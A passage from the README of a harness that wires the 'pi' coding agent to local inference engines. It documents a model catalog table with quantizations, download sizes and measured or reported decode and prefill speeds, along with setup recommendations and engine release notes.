harness' own engines. The key is stored in `models.json` (where pi reads it, set to owner-only 0600); prefer the environment variable to
`--key`, which shows up in the process list and your shell history.

`./harness status`, `./harness verify`, `./harness report` (host redacted), `./start.sh` and `./setup.sh --doctor` all work
for it, and uninstall removes the provider and the key. What it does not have: the NPU tools and the sidecar (a remote box
is not this machine's GPU or NPU), `./harness tune` (not measured), engine updates. Windows: `setup.ps1 -Url` already
handles a Strata, Maya or gufo server; `--endpoint` is Linux and macOS for now.

## Why there is no TabbyAPI engine

TabbyAPI (ExLlamaV3, EXL3 quants) was added and removed before any release. It is NVIDIA and Linux only, serves
stock weights only, calls itself a rolling-release hobby project, and nothing here could run it (no NVIDIA GPU on
the dev box). Strata's own tables put a 12 GB RTX 5070 with 64 GB RAM at 53-94 t/s decode on Qwen3.8-Flash-Next
(ISTA packs, older engine, self-reported), above the ~48-52 t/s a third-party guide measured on an RTX 5090 with
TabbyAPI, and Strata also runs on AMD, Windows and Mac. What EXL3 offers is quality per bit (KL 0.0177 at 3.05 bpw
against 0.0349 for a similar-size UD-IQ3_XXS GGUF, turboderp's chart). If you want it anyway, run TabbyAPI
yourself and point pi at it as any OpenAI-compatible server; the harness will not set it up or verify it.

## Other models on Strata and gufo

halogen serves its own Flash-Next, Qwen4 and Flint checkpoints. gufo and Strata can load more, chosen by one saved answer
(`./harness config` -> model, or the wizard's "Which model?" after you pick the engine; the recommendation can set it
for you). The list is `config/profiles.json` (`catalog`):

| id | engines | what | plan for (Strata's docs) |
|---|---|---|---|
| `flash-next` (default) | gufo, Strata, strix-llama.cpp | UD-Q4_K_XL: stock = Unsloth's, abliterated = brainnxdomain's Uncensored-Gufo build (same tensor layout; unofficial on Strata) | 104 GiB download; Strata: ~88 GB RAM + VRAM for every expert |
| `flash-next-iq3_s` / `-iq3_xxs` / `-iq2_xs` / `-q2_0` | Strata | ISTA-DASLab packs of the same model | 60 / 53 / 46 / 44 GB RAM, 84 / 76 / 68 / 66 GB download |
| `flash-next-coder` | Strata | ISTA-DASLab's Coder IQ1_M: half of each layer's experts, the ones kept for code (its authors: 91% of the full model's SWE-bench Verified); weaker outside code | 33 GB RAM, ~65 GB download |
| `flash-next-ud-iq4_xs` | Strata | Unsloth's UD-IQ4_XS (88.9% top-token match with Q8_0), downloaded by Strata itself; smaller than UD-Q4_K_XL, measured here at 43 t/s decode (battery median), and Strata's own pick on Strix Halo | 72 GB RAM, 94 GB download |
| `flash-next-ud-iq3_xxs` | osmos | osmos's `qwen38-ud-iq3_xxs` pack: Unsloth's UD-IQ3_XXS fully in GPU memory with its MTP head, 512K context; the Flash-Next route's last engine until it is measured here (110 GB+ RAM). Reported 51.5 t/s on code, 44.2 on prose, 963 t/s prefill (libosmos README, osmos 0.20.0); not measured here. Deprecated for new installs in libosmos v0.34.3+ (superseded by `qwen4-35b-a3b-q4` / `-fp8`; existing installs still run) | 87 GB download through libosmos's installer (osmos <=0.34.2) |
| `qwen4-q4` | **halogen** (`0.24.2`, drafter-v2 default + opt-in `HALOGEN_DRAFTER=block` dflash2-ht5-mixed), **CIRU** (`hrx-loom 0.3.0`), **gufo** (`0.40.0+`), **osmos** (`0.25.0+`), **Strata** (`0.2.26+`, `0.2.37+` DFlash2 default on + universal CPU-miss MoE & auto KV-spill + multi-arch speedups), **strix-llama.cpp** (Docker `b13672+`) | Qwen4-35B-A3B (35B MoE, 3B active, vision, MTP). CIRU serves `ciruai/Qwen4-35B-A3B-Ciru-MASTERCLASS` (G4/G3 core + Q8_0 PLE, 262K ctx through its `vision-mtp-256k` preset, MTP-3 with Qwen's 1207 draft, vision) on `hrx-loom 0.3.0`, reported 153.3 t/s decode (4-prompt mean; 163 on code) and 3,887 t/s prefill (128 GB Strix Halo, 120 W); measured here 162.0 t/s code and 3,433 t/s prefill at 16K (`share-v1`, 70 W). gufo `0.40.0+`, Strata `0.2.26+` (`0.2.37` overhauls the Qwen4 engine `0.1.89` across CUDA/HIP/SYCL/Metal with zero env vars: enables DFlash 2 drafting by default with a BF16 selector on `>= 16 GB` GPUs/UMA, adds universal concurrent CPU-miss MoE + auto KV-spill + double-buffered async `pp-pool` readahead, defaults Vision to CPU on `< 23 GB` discrete NVIDIA/AMD cards and GPU on `>= 23 GB` / UMA (`STRATA_VISION=gpu|cpu|off` overrides), auto-refreshes untouched saved run configs on upgrade (`state_epoch=2`, zero re-downloads), and reports 2,188 / 2,332 t/s 4K/16K prefill and 98.1 t/s decode@16K on Strix Halo Windows HIP UMA; also adds opt-in `GSQ-RCO-Q2_K_XL`, Abiray `GSQ-RCO-Q4_K_S-abliterated`, and CUDA-only AtomicChat Uncensored v6 builds), and strix-llama.cpp (Halobox v1.2.0) share Unsloth's `UD-Q4_K_XL` GGUF (`unsloth/Qwen4-35B-A3B-GGUF`, 2 shards + `mmproj-BF16.gguf` + `MTP/mtp-Qwen4-35B-A3B-Q8_0.gguf`, 256K default ctx). gufo drafts with the model's built-in `blk.40` MTP (`GUFO_QWEN4_MTP_SIDECAR=1` uses the Q8_0 sidecar), reported 82.1 t/s decode and 3,336 / 3,280 / 3,123 t/s prefill at 0 / 8K / 32K; measured here 114.6 t/s code and 2,624 t/s prefill at 16K with the 1207 head (`share-v1`, 70 W). strix-llama.cpp runs `-lm none -lzm on-direct` with the Q8_0 MTP sidecar, reported 55-58 t/s code decode and 2,117 / 1,850 t/s pp512 at 0 / 8K; measured here 58.4 t/s code and 1,864 t/s prefill at 16K with the 1204 head (`share-v1`, 70 W) | ~40 GB download for shared GGUF / halogen; ~44 GB for CIRU MASTERCLASS (`CIRU_FAMILY=qwen4-q4 server/start-ciru.sh --install`); ~65 GB for osmos |
| `qwen4-ht5` | **halogen** (`0.24.0+`) | Qwen4-35B-A3B `peonist-ai/halogen-qwen4-35b-a3b-ht5` (5-bit trellis quant, KL 0.035 / 92.3% BF16 top-1 agreement, vision, `dflash2-ht5-mixed` block drafter default, opt-in `HALOGEN_DRAFTER=mtp` for `drafter-v2`). Reported 126 greedy / 113 sampled t/s decode (328 / 302 at 8 streams; 145 / 137 on recorded chat/code/agent), 4,480 / 4,340 t/s prefill at 12K / 30K (128 GB Strix Halo, 117 W; not measured here) | ~46 GB download (`HALOGEN_FAMILY=qwen4-ht5 server/start-halogen.sh --install`), 128 GB Strix Halo |
| `qwen4-crown` | **CIRU** (`hrx-loom 0.3.0`) | Qwen4-35B-A3B `ciruai/Qwen4-35B-A3B-Ciru-CROWN` (Sovereign-78 Q8-class 31.55 GiB core + Q8_0 PLE, DFlash2 + MTP-3, vision, 1M ctx; includes fused GDN M>=128 capture fix, official Qwen sampling defaults, full-248K `presence_penalty`, rare-token DFlash2 shortlist, batched QSA scoring, adaptive-thinking tool-loop guard, images in tool results (`chat.loom`), opt-in `-k16-alpha`/`-it` presets, and optional `hrx-loom 0.3.0+ciru.5` wheel while staying compatible with stock `hrx-loom 0.3.0`; not measured here) | ~55 GB download (`CIRU_FAMILY=qwen4-crown server/start-ciru.sh --install`), 96+ GB Strix Halo |
| `qwen4-ultra` | **CIRU** (`hrx-loom 0.3.0`) | Qwen4-35B-A3B `ciruai/Qwen4-35B-A3B-CiruHaloUltra` (Q8_0 experts, dense weights, and PLE; BF16 hyperconnections; 262K ctx, MTP-3, vision). Reported 77.7 t/s decode (74.4 at 32K), 3,667 t/s 32K prefill, and 94.5% BF16 top-1 agreement (128 GB Strix Halo, 120 W; not measured here) | ~62 GB download (`CIRU_FAMILY=qwen4-ultra server/start-ciru.sh --install`), 128 GB Strix Halo |
| `qwen36-q4` | **strix-llama.cpp** (Docker), Strata | Qwen3.6-35B-A3B (small MoE, Unsloth GGUF with the MTP head); 85.3 t/s decode, 2,048 t/s prefill with the draft (measured) | 24 GB download or Strata's copy, 32 GB RAM |
| `ornith-q4` | **strix-llama.cpp** (Docker), Strata | Ornith-1.5-35B-A3B, the publisher's Q4_K_M GGUF: Qwen3.6's architecture (`qwen35moe`) with the MTP head kept (`blk.40.nextn.*`, read from the file's header), so `server/start-qwen36.sh` serves it with the same draft. Reported ~59 t/s at 8K depth without a draft (kingy.ai, llama-bench, 2026-11-12); not measured here | 23 GB download (`hf download ornith-ai/Ornith-1.5-35B-A3B-GGUF Ornith-1.5-35B-Q4_K_M.gguf --revision 12393612fd4f730ff5aadc23e9b8f9648aa49ceb --local-dir ~/LLMBench/models/ornith-1.5-35b-a3b`) or Strata's copy (0.2.23+, `--family ornith`), 22 GB RAM (Strata's figure) |
| `flint-q4` | **strix-llama.cpp** (Docker), halogen (preview) | Flint 40B A2.5B (Recursive, Apache-2.0). strix-llama.cpp: ggml-org's Q4_K_M GGUF, no draft model. halogen: `server/start-halogen.sh` runs the pinned `0.18.14-flint-preview` image with RecursiveSI's int4 weights (reported ~110 t/s at 1-2K, ~75 at 32K), GPU only: no NPU tools, no vision, and `upgrade-halogen.sh` refuses while Flint is saved. That wiring follows halogen's docs and has not run here, so halogen is Flint's second engine for now. Reported 53.6 t/s on real jobs on upstream llama.cpp b12458 (kingy.ai, Nov 14-24 2026); the pinned image (`b13600+`) has the `flint` architecture; not measured here | 24 GB download: `hf download ggml-org/Flint-GGUF Flint-Q4_K_M.gguf --revision b6763353f6f47bb4ae94f9f57d2d36906d2e4543 --local-dir ~/LLMBench/models/flint-40b-a2.5b`; halogen: 23 GB, fetched by the wizard (`start-halogen.sh --install`) |
| `qwen36-q6` / `-q8` | Strata | Qwen3.6-35B-A3B, larger quants (also run on llama.cpp with `QWEN36_ALT_MODEL`) | 44 / 52 GB RAM, 34 / 39 GB download |
| `qwen38-27b` | gufo | Qwen3.8 27B dense, UD-Q4_K_XL + DFlash2 draft, vision; abliterated = huihui-ai's UD-Q4_K_XL | 20 GB download |
| `qwen38-27b-q8` | gufo | same, UD-Q8_K_XL target (gufo's other qualified 27B file; its benchmarks: ~16 t/s mixed decode with DFlash2 vs ~27 for Q4) | 34 GB download, shares the draft and projector; abliterated = huihui-ai's UD-Q8_K_XL (same size) |
| `inkling2-mini` | CIRU, osmos, Strata, gufo | Inkling 2 Mini (26B looped MoE): CIRU's build with the DFlash 2 drafter (1M ctx, the route's first engine), osmos's pack of the release weights (1M ctx) or Strata's SQ-20 native pack with its DSpark drafter (0.2.20+, 128K ctx, text only, no thinking: `models.inkling2-strata`); gufo 0.37.0+ runs Unsloth's UD-Q4_K_XL with its DFlash2 drafter (0.40.0+ replaced DSpark), installed by `gufo model install` (`server/start-gufo-flashnext.sh --install`; reported 47.4 t/s plain, 59.4 on prose with DSpark and +14-26% with DFlash2, not measured here) | 20 GB download; Strata: 32 GB RAM |
| `tess-4.5` | CIRU | migtissera's Tess 4.5 26B-A3B, an Inkling 2 Mini fine-tune, on the v1.6.0 runtime its download bundles (own prefix). **Measured here (2026-11-30, bench-v1): 96.6 t/s decode on code, 61.8 prose, 2,149 t/s prefill at 8K; 70.6 / 1,877 at 32K.** Up in ~1 minute; a text, an image and a tool call answered correctly | 23 GB download |
| `inkling2-small` | osmos | Inkling 2 Small, osmos's `osmos-evo-inkling` pack: UD-IQ1_S + a 55.5 GB delta, ~84 GB resident beside SSD-streamed experts, 256K context. ~30 t/s decode and ~400 t/s prefill per the maintainer (not a `./harness tune` run); osmos 0.21.0's README: 22.5 drafted, 370 prefill | 160 GB download |
| `inkling2-mini-sq15` / `-sq10` / `-iq3_s` | Strata | Inkling 2 Mini, Strata's SQ-15 and SQ-10 native packs and ISTA-DASLab's GSQ-RCO IQ3_S GGUF (0.2.23+): smaller than SQ-20, so at least its 36.4 t/s | 24 / 16 / 16 GB RAM, 16 / 12 / 13 GB download |
| `inkling2-mini-liberated` | osmos | osmos's `inkling-2-mini-liberated` pack: s3bo2a10's uncensored Inkling, native NVFP4 / MXFP8 weights, 1M context; the full-size counterpart of `-s` | 20 GB download |
| `inkling2-mini-liberated-s` | osmos | osmos's `inkling-2-mini-liberated-s` pack: s3bo2a10's uncensored Inkling, NVFP4 core + Q2_0 outer layers, 1M context; smaller than the stock pack | 13 GB download |
| `hy4-flash` | osmos | Hy4-Flash Q3_K + DFly2 drafter (`hy4-flash` pack), 1M context streaming from SSD, text only (`libosmos` rejects image inputs); measured here at 29.5 t/s decode, 506.9 t/s prefill at 2K; thinking levels `none`, `low`, `high`, `max`. Deprecated for new installs in libosmos v0.34.3+ (existing installs still run) | 157 GB pack (`start-osmos.sh --install`, osmos <=0.34.2), 110 GB+ RAM |
| `hy4-flash-sq64` / `-sq96` / `-sq128` | Strata | Hy4-Flash native Strata builds (`0.2.25+`) with DFly2 and vision, 128K default context (`run-hy4-flash-sq-64/96/128.sh`); not measured here | 64 / 96 / 128 GB RAM + 8+ GB GPU, 131 / 158 / 182 GB download |
| `muse-glimmer-1.5` / `-iq2_xs` / `-q4` | osmos, Strata (`0.2.38+`) | Meta Muse-Glimmer 1.5 30B (dense 30B, Apache 2.0, DFlash-2 + ViT-G/14 vision, 128K-1M ctx). osmos (`0.33.0+`): Meta INT4-Q4_K repacked to FQ4 W4A8 (`18 GB`). Strata (`0.2.38+`, `--family glimmer`, `strata-glimmer` `0.1.90`, updated in `0.2.39` to `0.1.91` and bundled in Docker images): ISTA-DASLab `GSQ-RCO-IQ3_S` (`12.52 GiB`, default), `GSQ-RCO-IQ2_XS` (`10.23 GiB`, 11-12 GB cards), and Unsloth `UD-Q4_K_XL` (`14.61 GiB`) plus `1.53 GiB` DFlash-2 and `1.91 GiB` Q8_0 vision (`run-glimmer-*.sh`); not measured here | 16 / 16 / 24 GB RAM, 16 / 14 / 18 GB download |
| `deepseek-1214-strata` / `-iq1_m` / `-iq2_xxs` | Strata (`0.2.41+`) | DeepSeek-V4.1-Flash-1214 (`--family deepseek41`, `strata-dsv41` `0.1.93`, bundled in Docker images from `0.2.39+`; `0.2.40` fixes official 5-shard HF downloads and companion filenames; `0.2.41` fixes `--prompt-cache-spread` CLI launch and adds `--parallel N` multi-stream): ISTA-DASLab `GSQ-RCO-IQ1_S` (`96.71 GiB`, default), `GSQ-RCO-IQ1_M` (`112.73 GiB`), and `GSQ-RCO-IQ2_XXS` (`129.27 GiB`) + `103.00 GiB` `IQ4_NL` Engram + `7.92 GiB` DSpark-3 + `0.48 GiB` Q8_0 vision (`run-deepseek-v4.1-flash-gsq-rco-*.sh`), 256K on 12-16 GB GPUs / 1M on 24+ GB & UMA; not measured here | 64 GB RAM + 12+ GB GPU (or 64+ GB UMA), 208 / 224 / 241 GB download |
| `glm-5.3-flash` | Kyojin | GLM-5.3-Flash EXL3 (320B MoE, 18B active, `glm-5.3-exl3`) with MTP + DFlash2 drafting and vision, 131K-512K context; reported ~27.4-36.8 t/s decode, 633 t/s prefill at 8K (not measured here) | 100.1 GB weights + ~11 GB container, 128 GB Strix Halo |

Strata installs the non-default rows through its own `setup.sh --family F --model SIZE` (`scripts/install-strata.sh`,
which downloads their files); gufo's 27B comes from `scripts/download-qwen38-27b.sh` at the revisions gufo's docs pin
(`unsloth/Qwen3.8-27B-GGUF@4ca72078`, `z-lab/Qwen3.8-27B-DFlash2-GGUF@2d9571f8`; the sha256s match gufo's
`model-identities.json`). Picking the 27B in the model menu asks Q4 or Q8.

**Inkling 2 Mini on Strata (measured here 2026-11-24, `bench-v1`, Strata 0.2.20 image, engine 0.1.66 hip, SQ-20, 128K ctx,
power profile `custom`, nothing else running).** `./harness tune`: 36.4 t/s short-code decode, 863 t/s prefill at 8K. Full bench:
38.8 t/s code and 28.8 prose decode; 831 / 827 / 694 t/s prefill and 32.1 / 26.6 / 18.0 t/s code decode at 2K / 8K / 32K depth.
osmos on the same box and protocol (2026-11-23, 0.15.0: 47.3 t/s, 1,038 t/s at 8K; 0.22.1 on 2026-12-02: 48.2 t/s, 1,157 t/s at 8K), 1M context, so it stays ahead of Strata on the route (CIRU is first).
SQ-20 is Strata's own pick for 32+ GiB unified memory (`inkling_fit.py`); Strata downloads it on the first start (19.4 GB) and
serves it as `inkling-2-mini-sq-20`. Strata's build does not think: whatever `reasoning_effort` is sent it answers without
`reasoning_content` (its `inkling_family.py`: `HAS_THINKING = False`), so `models.inkling2-strata`, matched on Strata's
`inkling-2-mini-*` id, registers a non-reasoning model at the release's temperature 1.0 while osmos's
`osmos-inkling-2-mini` keeps `models.inkling2`. Tool calls work (a `read_file` call came back with the right arguments).
The launcher leaves pictures off (`VISION` unset), and Strata served 128K where its `--plan` in a bare container said 32K.

Not offered, though upstream has them: Swift 1.5, Unsloth Q5/Q6/Q8, Gyro and NVFP4
packs of Flash-Next. gufo qualifies Flash-Next on UD-Q4_K_XL only: the smaller quants `./harness recommend` can pick
for gufo are untested.
The stock/abliterated answer applies to `flash-next`, both 27B quants, `qwen4-q4` on halogen, gufo and strix-llama.cpp, Inkling 2 Mini on CIRU and
DeepSeek-V4.1-Flash on osmos; the rest (Strata's packs, Qwen4 on CIRU, osmos and Strata, Qwen3.6, Inkling and Hy4-Flash on osmos, GLM-5.3-Flash on Kyojin)
have no weights toggle, and the weights menu says so; osmos's liberated Inkling packs are separate models.

**What setup recommends.** Flash-Next needs a 128 GB Strix Halo (halogen, or gufo without the NPU) or 128 GB+ of VRAM;
below that it recommends Inkling 2 Mini. A smaller Strix Halo gets CIRU with its KV pool sized to the memory left (1M
context from ~90 GB addressable; less is arithmetic, not measured), or Strata's 19.4 GB pack when even that does not fit.
gufo and CIRU target Strix Halo (gfx1151) only, so every other AMD or NVIDIA box gets Strata for small models: Inkling 2 Mini from 32 GB
RAM, or with 128 GB+ VRAM the biggest Flash-Next ISTA pack whose RAM need fits (Strata's rule: experts + ~10 GB).
Nothing below 32 GB RAM. An abliterated answer keeps `flash-next`. The engine launchers are bash, so they run on Linux only.
Windows has a beta pi-side installer (`setup.ps1`, see the Windows paragraph above). On a Mac, run Strata natively and point pi
at it with `./setup.sh --strata <url>`; nothing else here is set up for macOS.

> [!WARNING]
> **Not all of the non-default rows have run here.** The sizes are Strata's MODELS.md / DETAILS.md and the Hugging Face
> repos; the run-script names are derived from Strata's `setup.py` (`run-<tag>.sh`); the 27B launch line is the one
> on gufo's docs page (0.31.0 lists `--speculative dflash2` and `--dflash-model` in `serve llm --help`).
> The tests cover the wizard, the launchers' file handling and the recommendation table, not a model start.

**DeepSeek-V4.1-Flash-1214 on gufo `0.43.0+` and Strata `0.2.41+`.** gufo `0.41.0` removed the older
DeepSeek V4 Flash and added DeepSeek V4.1 Flash, and `0.43.0` moved it to the `1214` release: `deepseek-1214-gufo`
(`deepseek41`, `UD-IQ2_XXS` 300.5 GB + DSpark 4.9 GB + vision 1.0 GB, streamed experts with a 92 GiB cache on 128 GB
Strix Halo), `deepseek-1214-gufo-q2` (`deepseek41-q2`, `UD-Q2_K_XL` 334.8 GB for 192 GB Gorgon Halo or two Strix Halo
hosts), and `deepseek-1214-gufo-q4` (`deepseek41-q4`, `UD-Q4_K_XL` 506.9 GB). `server/start-gufo-flashnext.sh --install`
fetches and checks each build through `gufo model install`.
Strata `0.2.39` brings DeepSeek-V4.1-Flash-1214 back with the new `strata-dsv41` engine bundled into its
Docker images (`tools/docker/fetch-engines.py`) across NVIDIA (CUDA 12/13, DGX Spark), AMD (Linux HIP
`halo`/`rx9070`/`rx7900`/`rx6000` and Windows HIP), Intel Arc (SYCL), and Apple Silicon (Metal); `0.2.40` (Control
`0.1.92`) fixes the official 5-shard public Hugging Face downloads (`ISTA-DASLab/DeepSeek-V4.1-Flash-1214-GSQ-RCO-GGUF`),
companion filenames (`DeepSeek-V4.1-Flash-1214-Engram-IQ4_NL.gguf` 103.00 GiB, `dspark-DeepSeek-V4.1-Flash-1214-MXFP4.gguf`
7.92 GiB, `mmproj-DeepSeek-V4.1-Flash-1214-Q8_0.gguf` 0.48 GiB), automatic tokenizer extraction, and Mac/Intel setup
routing; and `0.2.41` (engine `0.1.93`) fixes terminal/Docker CLI launch (`#11110`, omitting unsupported
`--prompt-cache-spread` on shape engines), wires `--parallel N` multi-stream serving (`#11128`), and lifts Intel Arc
Pro B70 speeds (+31-42.8% prefill, +26.2-37.2% decode). `deepseek-1214-strata` (`GSQ-RCO-IQ1_S`, 96.71 GiB,
`run-deepseek-v4.1-flash-gsq-rco-iq1_s.sh`), `deepseek-1214-strata-iq1_m` (`GSQ-RCO-IQ1_M`, 112.73 GiB), and
`deepseek-1214-strata-iq2_xxs` (`GSQ-RCO-IQ2_XXS`, 129.27 GiB) are wired into Strata's catalog (`--family deepseek41`,
`strata_min: 0.2.41`, DSpark-3 + SuffixDrafter on by default, Vision auto-routed to CPU on `<23.5 GiB` discrete GPUs
and GPU on `>=23.5 GiB` / UMA, single-chat turbo up to 256K ctx on 12-16 GB cards and parallel + 1M ctx on 24+ GB /
UMA). `models.osmos-deepseek-1214` matches `deepseek-v4.1-flash-gsq-rco-*` with DeepSeek-1214 sampling
(`temperature: 1.0`, `top_p: 1.0`). Reported `v0.2.39` speeds with DSpark-3 drafting: 118-221 t/s on RTX PRO 6000,
57-91 t/s on RTX 5090, 24-39 t/s on 12-16 GB RTX cards (3060 / 5060 Ti / 5070 Ti), 40-45 t/s on AMD R9700, and
unified-memory tuned on Strix Halo (not measured here).
Strata `0.2.39`-`0.2.41` also raise the `/v1` API request body limit from 12 MiB to 128 MiB (`STRATA_MAX_BODY_MIB`),
add raw-prompt `POST /v1/completions` (`#11115`), advertise run-config `"max_tokens"` in `/v1/models` and `/props`
(`#11113`), add automatic read-only HF cache reuse and TUI local-model deletion, ship `strata-q4-lite 0.1.93` everywhere
(`#11057`, fixing Linux AMD conversation-cache page faults `#10938`, integrated Radeon auto-cache cap `#10935`, 6-16 GB
prefill crashes, and Linux ROCm 10 packaging `#11089`), add opt-in Kujirachan CHiPS-Abliterated catalog builds for
Muse-Glimmer 1.5 and NemoChonk (`CHiPS-Ultra` / `CHiPS-Compact`), boost NemoChonk Windows CPU-assisted decode up to +86%
(`#11072`) with short-prompt crash (`#11047`) and standalone `--port` image (`#11017`) fixes, and improve Muse-Glimmer
1.5 (aspect-ratio-preserving Vision `#11109`, concurrent-response mixing fix `#10851`/`#10917`, nullable tool params
`#10918`, and 4x Volta / +55-67% 32K quantized-KV / 4x Intel Arc B70 speedups).

**Meta Muse-Glimmer 1.5 30B on Strata `0.2.38+`.** Strata `0.2.38` adds the unified `strata-glimmer` (`0.1.90`, upgraded
to `0.1.91` and pre-bundled in Docker images in `0.2.39+`) engine
across NVIDIA (CUDA 12/13, DGX Spark), AMD (Linux HIP `halo`/`rx9070`/`rx7900`/`rx6000` and Windows HIP), Intel Arc
(SYCL), and Apple Silicon (Metal). `muse-glimmer-1.5` (`GSQ-RCO-IQ3_S`, 12.52 GiB, `run-glimmer-gsq-rco-iq3_s.sh`),
`muse-glimmer-1.5-iq2_xs` (`GSQ-RCO-IQ2_XS`, 10.23 GiB, `run-glimmer-gsq-rco-iq2_xs.sh`), and `muse-glimmer-1.5-q4`
(`UD-Q4_K_XL`, 14.61 GiB, `run-glimmer-ud-q4_k_xl.sh`) are wired into Strata's catalog (`--family glimmer`, DFlash-2
1.53 GiB + SuffixDrafter on by default, ViT-G/14 Q8_0 Vision 1.91 GiB auto-routed to CPU on `<23.5 GiB` discrete GPUs
and GPU on `>=23.5 GiB` / UMA, 128K default / 1M max ctx; override with `STRATA_VISION=cpu|gpu|off` and
`STRATA_DRAFTING=auto|dflash2|off`). Strata `0.2.39` cuts Windows CPU Vision encoding from 12-20 min down to ~30 s,
adds streaming GPU Vision for AMD & tight-VRAM cards, fixes Mac/Intel long-context drafting with a 3.4x Mac chat
speedup, and makes Stop cancel immediately. `0.2.38` also fixes single-pass `strata update`, a Qwen4 thinking-to-code
fenced-block stall, and stale-server restart warnings. `models.muse-glimmer`
matches `osmos-muse-glimmer-1.5`, `muse-glimmer`, and `glimmer-*` with Meta's sampling (`temperature: 1.0`,
`top_p: 0.95`, `top_k: 64`) and Harmony ATEM thinking levels (`low` / `medium` / `high` / `xhigh`). Reported `v0.2.38`
chat / code-edit speeds: 55 / 108-193 t/s (`IQ2_XS`) and 35 t/s (`IQ3_S`) on Strix Halo, 180-210 / 367-1,635 t/s on
RTX 5090, 137-191 / 361-1,172 t/s on RTX 4090, and 104-133 / 201-536 t/s on AMD R9700 (not measured here).

**NemoChonk-Nano-95B-A7B on Strata `0.2.36+`, gufo `0.44.0+`, and CIRU `hrx-loom`.** Strata `0.2.36` upgrades `strata-nemochonk` to `0.1.87`
across NVIDIA (CUDA 12/13, DGX Spark), AMD Linux & Windows (per-family HIP builds including Strix Halo `halo`, RDNA4
`rx9070`, RDNA3 `rx7900`, RDNA2 `rx6000`), Intel Arc Pro B70 (SYCL), and Apple Silicon (Metal 4), and now bundles
`strata-nemochonk` inside Strata's Docker images (`cuda12`, `cuda13`, `rocm-gfx120x`, `rocm-gfx110x`, `rocm-gfx1151`).
`mistral-5-nano` (`Ultra`, 47.22 GiB, `run-nemochonk-ultra.sh`) and `mistral-5-nano-compact` (`Compact`, 35.53 GiB,
`run-nemochonk-compact.sh`) are wired into Strata's catalog (`--family nemochonk`, optional DMTP-5 1.00 GiB and Vision
1.62 GiB, 128K default / 1M max ctx, live context growth; override with `STRATA_VISION=cpu|gpu|off` and
`STRATA_DRAFTING=auto|mtp|off`). Strata `0.2.42` (engine `0.1.94`) adds all five official ISTA-DASLab GSQ-RCO GGUF builds
(`ISTA-DASLab/NemoChonk-Nano-95B-A7B-Preview-GSQ-RCO-GGUF`), wired as `mistral-5-nano-iq3_s` (`GSQ-RCO-IQ3_S`, 37.22 GiB,
99.9% quality), `mistral-5-nano-iq3_xxs` (`GSQ-RCO-IQ3_XXS`, 34.47 GiB), `mistral-5-nano-iq2_s` (`GSQ-RCO-IQ2_S`,
31.71 GiB), `mistral-5-nano-iq2_xs` (`GSQ-RCO-IQ2_XS`, 28.95 GiB), and `mistral-5-nano-iq2_xxs` (`GSQ-RCO-IQ2_XXS`,
26.21 GiB, `strata_min: 0.2.42`, `run-nemochonk-gsq-rco-*.sh`), with smarter hot-expert VRAM placement (up to 2x faster
on 8-24 GB GPUs), zero-OOM Vision defaults (CPU on `<= 32 GB` discrete cards, GPU on `>= 40 GB` / UMA), 2-GPU NVIDIA
GGUF peer-read fixes, 128K cold-prefill stability (`#11238`), fresh random default seeds, and Mac prefix checkpoints
(`#11148`). Strata `0.2.42` also delivers portable Linux `x86_64` Intel Arc SYCL packages across all five engine
components (`#11263`, refreshed `:0.2.42-sycl` image) with major Arc Pro B70 speedups across all four engines, fixes
Muse-Glimmer 1.5 prefix caching for images/rollbacks/`--parallel >= 2` (`#11186`) plus RDNA2/Blackwell/macOS 15-26
Metal compatibility (`#11178`, `#11201`), adds opt-in DeepSeek-V4.1-Flash-1214 `--gpu-mode peer` (`#11134`) and
`--decode-graphs on` (`#11250`), fixes AMD HIP FP16 prompt garble (`#11196`) and Linux 1M-context AMDGPU accounting
(`#11266`), and resolves P0 safety/update issues (Qwen4 model-delete isolation `#11199`, refuse delete while serving
`#11195`, `strata update` 2-minute lock hang `#11176`, and automatic damaged-engine repair `#11252`). Reported DMTP-5
speeds: 53.1 / 55.8 t/s (Ultra / Compact, 128K) and 65.1 / 74.4 t/s (`IQ3_S` / `IQ2_XXS` @ 64K) on Strix Halo Windows
HIP UMA, 344.0 / 353.1 t/s on RTX PRO 6000, and 247.3-351.2 t/s (`GSQ-RCO`, 64K) / 326.5-367.8 t/s (Ultra / Compact) on
RTX 5090 (not measured here).
`models.nemochonk` matches `nemochonk-ultra`, `nemochonk-compact`, `nemochonk-gsq-rco-*`, `nemochonk-nano-95b-a7b-q4`, and CIRU's
`Mistral-5-Nano-Ciru-*` ids with the model card's sampling (`temperature: 1.0`, `top_p: 1.0`, `min_p: 0.005`) and
thinking levels (`none` / `low` / `high` / `max`). gufo `0.44.0+` wires `mistral-5-nano` to its native
`nemochonk-nano-95b-a7b-q4` extension (Unsloth `UD-Q4_K_XL` ~54 GB + Q8_0 MTP sidecar + Pixtral `mmproj-BF16.gguf`;
`0.45.0` lifts reported Strix Halo speeds to 78.0 t/s decode / 2,532 t/s prefill at 4K and 302 t/s across 8 users, adds
automatic SSD expert streaming on 64 GB hosts, speeds up Qwen4-35B-A3B, Flash-Next, and DeepSeek-V4.1-Flash, fixes tool
calls whose values do not fit their schema type, and lets `gufo serve` auto-load a model ID's installed default drafter
and vision projector), and CIRU `hrx-loom 0.3.0` wires
`mistral-5-nano` (`ciruai/Mistral-5-Nano-95B-A7B-Ciru-MASTERCLASS`) and `mistral-5-nano-crown`
(`ciruai/Mistral-5-Nano-95B-A7B-Ciru-CROWN`). Both need a 128 GB Strix Halo: `server/start-ciru.sh` starts them as their model cards do,
with an elastic pool of 104 GB (MASTERCLASS) or 105 GB (CROWN) and 64 MiB request bodies (`CIRU_LOOM_MEM_BYTES`, `CIRU_LOOM_REQ_BYTES`).
Both packages include the tiled F16 WMMA FlashAttention-2 vision encoder (6-8x faster, with 90 redundant row-scale dispatches removed)
and an optional bundled `engine/hrx_loom-0.3.0+ciru.5` wheel (multi-turn prefix caching, tool-call streaming, `--prefix_cache_dir` NVMe cache)
while staying compatible with stock `hrx-loom 0.3.0`.

## Stock weights: one download for gufo and Strata

The stock default for both is **Unsloth's UD-Q4_K_XL** (`unsloth/Qwen3.8-Flash-Next-GGUF`, folder `UD-Q4_K_XL`,
4 shards, 103.7 GiB; the last shard is the n-gram table), because it is the layout gufo qualifies and the one
Strata runs from a `--gguf-dir`. `scripts/download-stock.sh` (offered by the wizard, `--yes` for scripts) fetches
**Unsloth Dynamic v3.1 (preview, since 2026-11-04)**, pinned to a commit (below): Unsloth reports UD-Q4_K_XL at
92.3% top-1 agreement and mean KLD 0.047 against the unquantized model, with 10-15% better benchmark accuracy than
other quants of the same size. It also fetches gufo's shared Q8 MTP head and the vision projector when missing and
